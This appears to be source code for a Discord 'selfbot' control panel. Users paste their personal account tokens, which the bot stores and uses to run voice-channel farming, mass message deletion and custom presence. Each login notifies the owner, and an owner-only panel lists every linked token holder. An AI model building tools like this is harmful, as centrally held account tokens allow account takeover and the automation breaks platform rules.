  if (interaction.customId.startsWith('modal:setting:')) {
    return handleSettingModal(interaction, interaction.customId.slice('modal:setting:'.length));
  }

  switch (interaction.customId) {
    case 'modal:auth':
      return handleAuthModal(interaction);
    case 'modal:farmcall':
      return handleFarmModal(interaction);
    case 'modal:clearuser':
      return handleClearUserModal(interaction);
    case 'modal:clearchannel':
      return handleClearChannelModal(interaction);
    case 'modal:savedms':
      return ui.respond(interaction, noticeBox('Recurso desativado', 'AntiCL e Backups (amigos e conversas) foram desativados neste painel.'), { ephemeral: true });
    case 'modal:trigger':
      return handleTriggerModal(interaction);
    case 'modal:rpcimage':
      return handleRpcImageModal(interaction);
    default:
      return undefined;
  }
}

async function handleAuthModal(interaction) {
  const token = interaction.fields.getTextInputValue('token');

  const loading = ui.container({
    color: 0x610d8b,
    title: 'Conectando conta',
    description: 'Detectando a origem do token e validando a conta no Discord…\nAguarde alguns segundos, esta mensagem será atualizada.',
  });

  await ui.send(interaction, ui.payload(loading, { ephemeral: true }));

  
  
  
  const previous = database.getLastAccount(interaction.user.id);

  try {
    const session = await sessions.login(interaction.user.id, token, { autoProfile: true });
    const profileId = session.clientProfile || settings.resolve(interaction.user.id).selfbotProfile;

    
    void notifyOwnerAccess(interaction.client, session, profileId);

    const box = ui.container({
      color: 0x57f287,
      title: 'Conta conectada',
      thumbnail: session.avatar,
      description:
        `Conta: **${session.tag}**\n`
        + `ID da conta: \`${session.userId}\`\n`
        + `Origem do token: **${resolveProfile(profileId).label}**`,
    });

    
    try {
      await logs.accountConfigured({
        panelUserId: interaction.user.id,
        member: interaction.user,
        account: session,
        previous,
      });
    } catch (error) {
      console.error('[LOGS] Falha ao registrar log da conta:', error.message);
    }

    
    const nextTool = pendingTool.get(interaction.user.id);
    pendingTool.delete(interaction.user.id);
    if (nextTool && nextTool !== 'auth' && nextTool !== 'logout') {
      await ui.edit(interaction, box);
      return await runCommandChoice(interaction, nextTool);
    }

    return ui.edit(interaction, box);
  } catch (error) {
    return ui.edit(interaction, errorBox('Falha ao vincular token', logs.redact(error.message)));
  }
}

async function handleFarmModal(interaction) {
  const guildId = interaction.fields.getTextInputValue('guildId').trim();
  const channelId = interaction.fields.getTextInputValue('channelId').trim();

  if (!isSnowflake(guildId) || !isSnowflake(channelId)) {
    return ui.respond(
      interaction,
      errorBox('IDs inválidos', 'Informe IDs de servidor e canal válidos (apenas números).'),
      { ephemeral: true },
    );
  }

  const session = await actionSession(interaction);
  if (!session) return;

  return execute({
    interaction,
    session,
    command: 'farmCall',
    args: { guildId, channelId },
    
    
    thread: true,
  });
}

async function handleClearUserModal(interaction) {
  const userId = interaction.fields.getTextInputValue('userId').trim();

  if (!isSnowflake(userId)) {
    return ui.respond(
      interaction,
      errorBox('ID inválido', 'Informe um ID de usuário válido (apenas números).'),
      { ephemeral: true },
    );
  }

  const session = await actionSession(interaction);
  if (!session) return;

  return execute({
    interaction,
    session,
    command: 'clearDms',
    args: { userId },
  });
}

async function handleClearChannelModal(interaction) {
  const channelId = interaction.fields.getTextInputValue('channelId').trim();

  if (!isSnowflake(channelId)) {
    return ui.respond(
      interaction,
      errorBox('ID inválido', 'Informe um ID de canal válido (apenas números).'),
      { ephemeral: true },
    );
  }

  const session = await actionSession(interaction);
  if (!session) return;

  return execute({
    interaction,
    session,
    command: 'clearDms',
    args: { channelId },
  });
}

async function handleTriggerModal(interaction) {
  const prefix = interaction.fields.getTextInputValue('prefix').trim().toLowerCase();

  if (!prefix) {
    return ui.respond(
      interaction,
      errorBox('Palavra-chave vazia', 'Informe uma palavra-chave para ativar o Trigger Clear.'),
      { ephemeral: true },
    );
  }

  const session = await actionSession(interaction);
  if (!session) return;

  return execute({
    interaction,
    session,
    command: 'triggerClear',
    args: { action: 'activate', newPrefix: prefix },
  });
}

async function handleSettingModal(interaction, key, rpcEditor = false) {
  const userId = interaction.user.id;

  try {
    if (key === 'farm_defaults') {
      const guildId = interaction.fields.getTextInputValue('guildId').trim();
      const channelId = interaction.fields.getTextInputValue('channelId').trim();

      if (guildId && !isSnowflake(guildId)) throw new Error('ID de servidor inválido.');
      if (channelId && !isSnowflake(channelId)) throw new Error('ID de canal inválido.');

      settings.set(userId, 'farm_guild_id', guildId);
      settings.set(userId, 'farm_channel_id', channelId);
    } else {
      const settingKey = SETTING_KEYS[key];
      if (!settingKey) throw new Error('Configuração desconhecida.');

      let value = interaction.fields.getTextInputValue('value').trim();
      validateSetting(key, value);
      if (key === 'rpc_status') value = value.toLowerCase();
      if (key === 'rpc_type') value = value.toUpperCase();

      settings.set(userId, settingKey, value);

      if (key.startsWith('rpc_')) {
        if (key !== 'rpc_status') settings.set(userId, 'rpc_mode', 'custom');
        const applied = applyRpc(userId);
        if (rpcEditor) return ui.respond(interaction, rpcMenuBox(sessions.get(userId), userId, rpcSaveNote(sessions.get(userId), applied), true), { ephemeral: true });
      }
    }

    return ui.respond(interaction, settingsBox(interaction), { ephemeral: true });
  } catch (error) {
    return ui.respond(
      interaction,
      errorBox('Configuração inválida', error.message),
      { ephemeral: true },
    );
  }
}

async function handleRpcImageModal(interaction) {
  const userId = interaction.user.id;
  const session = sessions.get(userId);
  const value = interaction.fields.getTextInputValue('image').trim();
  try {
    settings.set(userId, 'rpc_image', value);
    if (value) settings.set(userId, 'rpc_mode', 'custom');
    const applied = applyRpc(userId);
    return ui.respond(interaction, rpcMenuBox(session, userId, rpcSaveNote(session, applied)), { ephemeral: true });
  } catch (error) {
    return ui.respond(interaction, errorBox('Imagem inválida', error.message), { ephemeral: true });
  }
}





function showAuthModal(interaction) {
  const modal = new ModalBuilder()
    .setCustomId('modal:auth')
    .setTitle('Cadastrar ou atualizar conta')
    .addComponents(
      ui.row(
        new TextInputBuilder()
          .setCustomId('token')
          .setLabel('Token da conta Discord')
          .setPlaceholder('Cole o token da sua conta')
          .setStyle(TextInputStyle.Short)
          .setMinLength(20)
          .setMaxLength(200)
          .setRequired(true),
      ),
    );
  return ui.openModal(interaction, modal);
}

function commandsBox() {
  const menu = new StringSelectMenuBuilder()
    .setCustomId('panel:commands')
    .setPlaceholder('Selecione um comando')
    .addOptions(
      COMMAND_OPTIONS.map((option) => {
        const item = new StringSelectMenuOptionBuilder()
          .setLabel(option.label)
          .setDescription(option.description)
          .setValue(option.value)
          .setEmoji(emojiFor(option.value));
        return item;
      }),
    );

  return ui.container({
    color: 0x2b6cff,
    title: 'Comandos',
    description:
      'Os comandos abaixo usam **somente o token vinculado ao seu ID**.\n'
      + 'O progresso e o resultado de cada ação aparecem aqui.',
    rows: [ui.row(menu), ui.row(backButton())],
  });
}

function showCommandsMenu(interaction) {
  return ui.respond(interaction, commandsBox(), { ephemeral: true });
}

function settingsBox(interaction, { note = null } = {}) {
  const userId = interaction.user.id;
  const prefs = settings.resolve(userId);
  const rpc = settings.rpcConfig(userId);

  const menu = new StringSelectMenuBuilder()
    .setCustomId('settings:main')
    .setPlaceholder('Escolha o que configurar')
    .addOptions(
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_toggle')
        .setLabel(rpc.enabled ? 'Desativar Rich Presence' : 'Ativar Rich Presence'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_name')
        .setLabel('Nome do Rich Presence'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_application_id')
        .setLabel('ID da aplicação')
        .setDescription('Application ID usado pela atividade'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_type')
        .setLabel('Tipo da atividade')
        .setDescription('Playing, Streaming, Listening, Watching ou Competing'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_url')
        .setLabel('URL da atividade')
        .setDescription('Obrigatória para Streaming'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_details')
        .setLabel('Detalhes do Rich Presence'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_state')
        .setLabel('Estado do Rich Presence'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_image')
        .setLabel('Imagem do Rich Presence'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_large_text')
        .setLabel('Texto ao passar na imagem'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_status')
        .setLabel('Status da conta (online/idle/dnd)'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_button1_label')
        .setLabel('Botão 1: texto'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_button1_url')
        .setLabel('Botão 1: URL'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_button2_label')
        .setLabel('Botão 2: texto'),
      new StringSelectMenuOptionBuilder()
        .setValue('rpc_button2_url')
        .setLabel('Botão 2: URL'),
      new StringSelectMenuOptionBuilder()
        .setValue('farm_defaults')
        .setLabel('Padrões do Farm Call')
        .setDescription('Servidor e canal usados por padrão'),
      new StringSelectMenuOptionBuilder()
        .setValue('panel_color')
        .setLabel('Cor do painel')
        .setDescription('Ex.: #2b6cff'),
      new StringSelectMenuOptionBuilder()
        .setValue('panel_banner')
        .setLabel('Banner do painel')
        .setDescription('URL da imagem de banner'),
      new StringSelectMenuOptionBuilder()
        .setValue('panel_footer')
        .setLabel('Rodapé do painel'),
      new StringSelectMenuOptionBuilder()
        .setValue('reset')
        .setLabel('Restaurar padrões')
        .setDescription('Voltar tudo ao padrão do bot')
    );

  return ui.container({
    color: 0x2b6cff,
    title: 'Suas configurações',
    description: note || undefined,
    fields: [
      {
        name: 'Rich Presence',
        value:
          `Status: **${rpc.enabled ? 'ativado' : 'desativado'}**\n`
          + `Modo: ${rpc.mode === 'custom' ? 'Personalizado' : 'Automático'}\n`
          + `Nome: ${rpc.name}\n`
          + `Detalhes: ${rpc.details}\n`
          + `Estado: ${rpc.defaultState}\n`
          + `Imagem: ${rpc.defaultImage ? `\`${truncate(rpc.defaultImage, 60)}\`` : 'avatar da conta'}\n`
          + `Status da conta: \`${rpc.status}\``,
      },
      {
        name: 'Farm Call padrão',
        value: `Servidor: \`${prefs.farmGuildId || '-'}\` • Canal: \`${prefs.farmChannelId || '-'}\``,
      },
      {
        name: 'Aparência',
        value:
          `Cor: \`${prefs.panelColor}\` • Banner: ${prefs.panelBanner ? 'configurado' : 'padrão'}\n`
          + `Rodapé: ${prefs.panelFooter}`,
      },
      {
        name: 'Logs',
        value: 'Canal de auditoria centralizado pelo administrador.',
      },
    ],
    rows: [ui.row(menu), ui.row(backButton())],
  });
}

 
function rpcSaveNote(session, applied) {
  if (!session) return '💾 Rich Presence salvo. Ele será aplicado quando a conta for conectada.';
  if (applied === false) return '⚠️ Rich Presence salvo, mas não foi possível aplicar agora. Confira a conta conectada.';
  return '✅ Rich Presence salvo e aplicado na sua conta.';
}

 
function rpcMenuBox(session, userId, note = null) {
  return settingsBox({ user: { id: userId } }, { note: note || rpcSaveNote(session, true) });
}

function showSettingsMenu(interaction, { update = false } = {}) {
  return ui.respond(interaction, settingsBox(interaction), { update });
}

const ADMIN_PAGE_SIZE = 25;

 
function adminAccounts() {
  const seen = new Set();
  const list = [];
  for (const account of database.listAccounts()) {
    if (seen.has(account.panel_user_id)) continue;
    seen.add(account.panel_user_id);
    list.push(account);
  }
  return list;
}

function adminBox(page = 0) {
  const accounts = adminAccounts();
  const totals = database.stats();
  const pages = Math.max(1, Math.ceil(accounts.length / ADMIN_PAGE_SIZE));
  const current = Math.min(Math.max(Number(page) || 0, 0), pages - 1);
  const slice = accounts.slice(current * ADMIN_PAGE_SIZE, (current + 1) * ADMIN_PAGE_SIZE);

  const lines = slice.slice(0, 15).map((account) => {
    const stats = database.stats(account.panel_user_id);
    return `• <@${account.panel_user_id}> → **${account.tag || account.username || account.user_id}** `
      + `— ${stats.accounts} conta(s)`;
  });

  const rows = [];

  if (accounts.length) {
    const menu = new StringSelectMenuBuilder()
      .setCustomId('admin:user')
      .setPlaceholder('Abrir um ID')
      .addOptions(
        slice.map((account) => {
          const stats = database.stats(account.panel_user_id);
          return new StringSelectMenuOptionBuilder()
            .setLabel(truncate(account.tag || account.username || account.panel_user_id, 100))
            .setDescription(truncate(
              `ID ${account.panel_user_id} • ${stats.accounts} conta(s)`,
              100,
            ))
            .setValue(account.panel_user_id);
        }),
      );
    rows.push(ui.row(menu));
  }

  
  const nav = [];
  if (current > 0) {
    nav.push(new ButtonBuilder()
      .setCustomId(`admin:page:${current - 1}`)
      .setLabel('Anterior')
      .setStyle(ButtonStyle.Secondary));
  }
  nav.push(
    new ButtonBuilder()
      .setCustomId('admin:refresh')
      .setLabel('Atualizar')
      .setStyle(ButtonStyle.Primary),
  );
  if (current < pages - 1) {
    nav.push(new ButtonBuilder()
      .setCustomId(`admin:page:${current + 1}`)
      .setLabel('Próxima')
      .setStyle(ButtonStyle.Secondary));
  }
  nav.push(backButton());
  rows.push(ui.row(...nav));

  return ui.container({
    color: 0xfaa61a,
    title: 'Central Featx',
    fields: [
      {
        name: 'Resumo',
        value:
          `**IDs com token:** ${totals.users}\n`
          + `**Contas vinculadas:** ${totals.accounts}`,
      },
      {
        name: 'IDs vinculados',
        value: lines.length ? lines.join('\n') : 'Nenhum token vinculado ainda.',
      },
    ],
    footer: `Visão administrativa • página ${current + 1}/${pages}`,
    rows,
  });
}

function adminUserBox(panelUserId, account) {
  const stats = database.stats(panelUserId);
  const active = sessions.get(panelUserId);

  return ui.container({
    color: 0x2b6cff,
    title: `ID de ${account.tag || account.username || panelUserId}`,
    fields: [
      {
        name: 'Identificação',
        value:
          `**ID do Discord:** <@${panelUserId}> \`${panelUserId}\`\n`
          + `**Token vinculado:** **${account.tag || account.username}** \`${account.user_id}\`\n`
          + `**Online agora:** ${active ? 'sim' : 'não'}`,
      },
      {
        name: 'Resumo',
        value: `**${stats.accounts}** conta(s)`,
      },
    ],
    footer: 'Central Featx • somente leitura',
    rows: [ui.row(backButton('admin:back', 'Voltar à Central'))],
  });
}

function showAdminPanel(interaction, { update = false, page = 0 } = {}) {
  if (!isOwner(interaction.user.id)) {
    return ui.respond(
      interaction,
      errorBox('Acesso restrito', 'Apenas owners podem ver a Central.'),
      { ephemeral: true },
    );
  }

  
  
  return ui.respond(interaction, adminBox(page), { update, allowPublicUpdate: update });
}

function showSettingModal(interaction, key, rpcEditor = false) {
  const userId = interaction.user.id;
  const prefs = settings.resolve(userId);

  const configs = {
    rpc_application_id: {
      title: 'ID da aplicação',
      fields: [{
        id: 'value', label: 'Application ID', value: prefs.raw.rpc_application_id || '', placeholder: truncate(prefs.rpcApplicationId || '', 100), max: 22,
      }],
    },
    rpc_type: {
      title: 'Tipo da atividade',
      fields: [{
        id: 'value',
        label: 'Tipo da atividade',
        value: prefs.raw.rpc_type || '',
        placeholder: 'PLAYING, STREAMING, LISTENING, WATCHING, COMPETING',
        max: 20,
      }],
    },
    rpc_url: {
      title: 'URL da atividade',
      fields: [{
        id: 'value', label: 'URL', value: prefs.raw.rpc_url || '', placeholder: truncate(prefs.rpcUrl || '', 100), max: 300,
      }],
    },
    rpc_name: {
      title: 'Nome do Rich Presence',
      fields: [{
        id: 'value',
        label: 'Nome',
        value: prefs.raw.rpc_name || '', placeholder: truncate(prefs.rpcName || '', 100),
        max: 128,
      }],
    },
    rpc_details: {
      title: 'Detalhes do Rich Presence',
      fields: [{
        id: 'value',
        label: 'Detalhes',
        value: prefs.raw.rpc_details || '', placeholder: truncate(prefs.rpcDetails || '', 100),
        max: 128,
      }],
    },
    rpc_state: {
      title: 'Estado do Rich Presence',
      fields: [{
        id: 'value',
        label: 'Estado',
        value: prefs.raw.rpc_state || '', placeholder: truncate(prefs.rpcState || '', 100),
        max: 128,
      }],
    },
    rpc_image: {
      title: 'Imagem do Rich Presence',
      fields: [{
        id: 'value',
        label: 'URL da imagem',
        placeholder: 'Deixe vazio para usar o avatar',
        value: prefs.raw.rpc_image || '',
        max: 300,
      }],
    },
    rpc_large_text: {
      title: 'Texto da imagem',
      fields: [{
        id: 'value',
        label: 'Texto exibido ao passar na imagem',
        value: prefs.raw.rpc_large_text || '', placeholder: truncate(prefs.rpcLargeText || '', 100),
        max: 128,
      }],
    },
    rpc_status: {
      title: 'Status da conta',
      fields: [{
        id: 'value',
        label: 'online, idle, dnd ou invisible',
        value: prefs.raw.rpc_status || '', placeholder: truncate(prefs.rpcStatus || '', 100),
        max: 20,
      }],
    },
    rpc_button1_label: {
      title: 'Botão 1: texto',
      fields: [{
        id: 'value', label: 'Texto do botão', value: prefs.rpcButton1Label || '', max: 32,
      }],
    },
    rpc_button1_url: {
      title: 'Botão 1: URL',
      fields: [{
        id: 'value', label: 'URL do botão', value: prefs.rpcButton1Url || '', max: 512,
      }],
    },
    rpc_button2_label: {
      title: 'Botão 2: texto',
      fields: [{
        id: 'value', label: 'Texto do botão', value: prefs.rpcButton2Label || '', max: 32,
      }],
    },
    rpc_button2_url: {
      title: 'Botão 2: URL',
      fields: [{
        id: 'value', label: 'URL do botão', value: prefs.rpcButton2Url || '', max: 512,
      }],
    },
    panel_color: {
      title: 'Cor do painel',
      fields: [{
        id: 'value',
        label: 'Cor hexadecimal',
        placeholder: '#2b6cff',
        value: prefs.raw.panel_color || '',
        max: 7,
      }],
    },
    panel_banner: {
      title: 'Banner do painel',
      fields: [{
        id: 'value',
        label: 'URL do banner',
        placeholder: 'Deixe vazio para usar o padrão',
        value: prefs.raw.panel_banner || '',
        max: 300,
      }],
    },
    panel_footer: {
      title: 'Rodapé do painel',
      fields: [{
        id: 'value',
        label: 'Texto do rodapé',
        value: prefs.raw.panel_footer || '',
        max: 200,
      }],
    },
    farm_defaults: {
      title: 'Padrões do Farm Call',
      fields: [
        {
          id: 'guildId',
          label: 'ID do servidor padrão',
          placeholder: 'Deixe vazio para limpar',
          value: prefs.raw.farm_guild_id || '',
          max: 22,
        },
        {
          id: 'channelId',
          label: 'ID do canal de voz padrão',
          placeholder: 'Deixe vazio para limpar',
          value: prefs.raw.farm_channel_id || '',
          max: 22,
        },
      ],
    },
  };

  const configItem = configs[key];
  if (!configItem) return undefined;

  const modal = new ModalBuilder()
    .setCustomId(`${rpcEditor ? "modal:rpcedit" : "modal:setting"}:${key}`)
    .setTitle(configItem.title);

  for (const field of configItem.fields) {
    const input = new TextInputBuilder()
      .setCustomId(field.id)
      .setLabel(field.label)
      .setStyle(TextInputStyle.Short)
      .setMaxLength(field.max || 100)
      .setRequired(false);

    if (field.placeholder) input.setPlaceholder(field.placeholder);
    if (field.value) input.setValue(truncate(field.value, field.max || 100));

    modal.addComponents(ui.row(input));
  }

  return ui.openModal(interaction, modal);
}





 
function clearModeBox() {
  const menu = new StringSelectMenuBuilder()
    .setCustomId('cleardms:mode')
    .setPlaceholder('Onde deseja limpar?')
    .addOptions(
      new StringSelectMenuOptionBuilder()
        .setValue('all')
        .setLabel('Todas as DMs')
        .setDescription('Apaga suas mensagens em todas as conversas privadas'),
      new StringSelectMenuOptionBuilder()
        .setValue('user')
        .setLabel('Uma DM (usuário)')
        .setDescription('Apaga suas mensagens na DM de um usuário'),
      new StringSelectMenuOptionBuilder()
        .setValue('channel')
        .setLabel('Um canal')
        .setDescription('Apaga suas mensagens em um canal específico'),
    );

  return ui.container({
    color: 0x2b6cff,
    title: 'Limpar Mensagens (CL)',
    description: 'Escolha onde apagar as mensagens enviadas pela sua conta.',
    rows: [ui.row(menu), ui.row(backButton())],
  });
}

function showClearUserModal(interaction) {
  const modal = new ModalBuilder()
    .setCustomId('modal:clearuser')
    .setTitle('Limpar mensagens em uma DM')
    .addComponents(
      ui.row(
        new TextInputBuilder()
          .setCustomId('userId')
          .setLabel('ID do usuário')
          .setPlaceholder('Ex.: 123456789012345678')
          .setStyle(TextInputStyle.Short)
          .setMinLength(16)
          .setMaxLength(22)
          .setRequired(true),
      ),
    );
  return ui.openModal(interaction, modal);
}

function showClearChannelModal(interaction) {
  const modal = new ModalBuilder()
    .setCustomId('modal:clearchannel')
    .setTitle('Limpar mensagens em um canal')
    .addComponents(
      ui.row(
        new TextInputBuilder()
          .setCustomId('channelId')
          .setLabel('ID do canal')
          .setPlaceholder('Ex.: 123456789012345678')
          .setStyle(TextInputStyle.Short)
          .setMinLength(16)
          .setMaxLength(22)
          .setRequired(true),
      ),
    );
  return ui.openModal(interaction, modal);
}

function showTriggerMenu(interaction, session) {
  const { getTriggerStatus } = require('../commands/triggerclear');
  const status = session ? getTriggerStatus(session.client) : { active: false, prefix: null };

  const buttons = ui.row(
    new ButtonBuilder()
      .setCustomId('trigger:activate')
      .setLabel('Ativar')
      .setStyle(ButtonStyle.Success),
    new ButtonBuilder()
      .setCustomId('trigger:deactivate')
      .setLabel('Desativar')
      .setStyle(ButtonStyle.Secondary),
    new ButtonBuilder()
      .setCustomId('trigger:status')
      .setLabel('Status')
      .setStyle(ButtonStyle.Primary),
  );

  return ui.respond(
    interaction,
    ui.container({
      color: 0x2b6cff,
      title: 'Trigger Clear',
      description:
        'Ao digitar a palavra-chave em qualquer canal, suas próprias mensagens '
        + 'naquele canal são apagadas.\n\n'
        + `Status: **${status.active ? 'ativo' : 'inativo'}**`
        + (status.prefix ? ` • palavra: \`${status.prefix}\`` : ''),
      rows: [buttons, ui.row(backButton())],
    }),
    { ephemeral: true },
  );
}

function showTriggerModal(interaction) {
  const modal = new ModalBuilder()
    .setCustomId('modal:trigger')
    .setTitle('Ativar Trigger Clear')
    .addComponents(
      ui.row(
        new TextInputBuilder()
          .setCustomId('prefix')
          .setLabel('Palavra-chave')
          .setPlaceholder('Ex.: .clear')
          .setStyle(TextInputStyle.Short)
          .setMaxLength(50)
          .setRequired(true),
      ),
    );
  return ui.openModal(interaction, modal);
}





function validateSetting(key, value) {
  if (!value) return;

  if (key === 'rpc_image' || key === 'panel_banner' || key === 'rpc_url'
    || key === 'rpc_button1_url' || key === 'rpc_button2_url') {
    if (!/^https?:\/\//i.test(value)) throw new Error('Informe uma URL http/https válida.');
    return;
  }

  if (key === 'rpc_application_id' && !/^\d{15,25}$/.test(value)) {
    throw new Error('O Application ID deve conter apenas números (15 a 25 dígitos).');
  }

  if (key === 'rpc_type' && !RPC_TYPES.includes(value.toUpperCase())) {
    throw new Error('Tipo inválido. Use PLAYING, STREAMING, LISTENING, WATCHING ou COMPETING.');
  }

  if (key === 'panel_color') {
    if (!/^#[0-9a-f]{6}$/i.test(value)) throw new Error('Use uma cor no formato #RRGGBB.');
    return;
  }

  if (key === 'rpc_status') {
    if (!RPC_STATUSES.includes(value.toLowerCase())) {
      throw new Error('Status inválido. Use online, idle, dnd ou invisible.');
    }
  }

  if (key.startsWith('log_channel_')) {
    if (!/^\d{15,25}$/.test(value)) {
      throw new Error('ID de canal inválido. Informe apenas os números do ID.');
    }
  }

  if (key === 'log_webhook') {
    
    
    let url;
    try {
      url = new URL(value);
    } catch (error) {
      throw new Error('Informe uma URL de webhook válida (https).');
    }

    const hosts = new Set([
      'discord.com',
      'discordapp.com',
      'canary.discord.com',
      'ptb.discord.com',
    ]);

    if (url.protocol !== 'https:'
      || !hosts.has(url.hostname.toLowerCase())
      || !/^\/api\/webhooks\/\d{15,25}\/[A-Za-z0-9_-]+$/.test(url.pathname)
      || url.username || url.password || url.search || url.hash) {
      throw new Error('Use uma URL https de webhook do Discord (discord.com/api/webhooks/...).');
    }
    return;
  }
}

function applyRpc(userId) {
  const session = sessions.get(userId);
  if (!session) return false;
  const prefs = settings.resolve(userId);
  
  return prefs.rpcEnabled ? startRPC(session) : disableRPC(session);
}

function confirmLogout(interaction) {
  if (!linkedAccountOf(interaction)) {
    return ui.respond(
      interaction,
      noticeBox('Nenhuma conta cadastrada', 'Você ainda não possui uma conta salva.'),
      { ephemeral: true },
    );
  }

  return confirmAction(
    interaction,
    'logout',
    'Desconectar conta',
    'Esta ação encerra a sessão e remove o cadastro e o token salvos. Deseja continuar?',
  );
}

function confirmAction(interaction, action, title, description, { update = false } = {}) {
  const panelUserId = interaction.user.id;
  const fingerprint = confirmationFingerprint(panelUserId, sessions.get(panelUserId), linkedAccountOf(interaction));
  const confirmId = `confirm:${action}:${panelUserId}:${fingerprint}`;

  const buttons = ui.row(
    new ButtonBuilder()
      .setCustomId(confirmId)
      .setLabel('Confirmar')
      .setStyle(ButtonStyle.Danger),
    new ButtonBuilder()
      .setCustomId('cancel')
      .setLabel('Cancelar')
      .setStyle(ButtonStyle.Secondary),
  );

  const box = ui.container({
    color: 0xfaa61a,
    title: `${title}`,
    description,
    rows: [buttons],
  });

  return ui.respond(interaction, box, { update });
}

function startRun(interaction, session, command, args) {
  
  
  return execute({ interaction, session, command, args, thread: command === 'farmCall' });
}

module.exports = { handleInteraction };